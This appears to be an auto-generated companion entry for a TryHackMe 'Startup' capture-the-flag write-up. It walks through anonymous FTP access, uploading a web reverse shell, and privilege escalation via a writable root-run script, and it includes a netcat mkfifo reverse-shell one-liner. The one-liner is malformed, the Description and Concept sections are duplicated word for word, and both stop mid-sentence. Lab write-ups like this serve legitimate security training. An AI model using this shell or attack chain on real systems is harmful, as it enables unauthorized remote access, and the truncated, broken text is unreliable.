# Startup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-69DF5BF7B9CA124F`
> Repository: munazzir/Tryhackme-Writeup
> Original path: Startup.md
> Source: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Startup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

write-up for Tryhackme room Startup Difficulty level - Easy Start with Nmap scan Result show Anonymous FTP login possible we log in to FTP, download available files and go through all directories Now go to web page, its look empty so run gobuster on it when we go through the "/files" we can notice the same documents which we found in FTP login, so if we can upload a Reverse Shell to using FTP login we can get shell Upload your prefer reverse shell code, you can find some reverse shell here Upload reverse shell into "ftp" folder then navigate into location in browser and execute the code. Success result would be like this we need to change into stable shell for type this command and get stable shell. when we go thought directories we come across ".pcapng" file which is inside incident folder, download the file to local PC and analysis the packets. when we analyses the file we notice some

## Concept

write-up for Tryhackme room Startup Difficulty level - Easy Start with Nmap scan Result show Anonymous FTP login possible we log in to FTP, download available files and go through all directories Now go to web page, its look empty so run gobuster on it when we go through the "/files" we can notice the same documents which we found in FTP login, so if we can upload a Reverse Shell to using FTP login we can get shell Upload your prefer reverse shell code, you can find some reverse shell here Upload reverse shell into "ftp" folder then navigate into location in browser and execute the code. Success result would be like this we need to change into stable shell for type this command and get stable shell. when we go thought directories we come across ".pcapng" file which is inside incident folder, download the file to local PC and analysis the packets. when we analyses the file we notice some

## Objective

Reproduce the documented solution for Startup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Privilege Escalation

## Tools

nmap, gobuster, netcat, python, file

## Phases

### privilege_escalation: Privilege Escalation

There is script which is owned by root when execute it will echo which written in "/etc/print.sh" this file owed by lennie we can write the file so we can edit and another shell inside it. after adding this to file, execute or wait some time. Finally root.

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc  9999 >/tmp/f/
```

## Source

- Repository: `munazzir/Tryhackme-Writeup`
- Path: `Startup.md`
- Commit: `f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e`
- URL: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Startup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
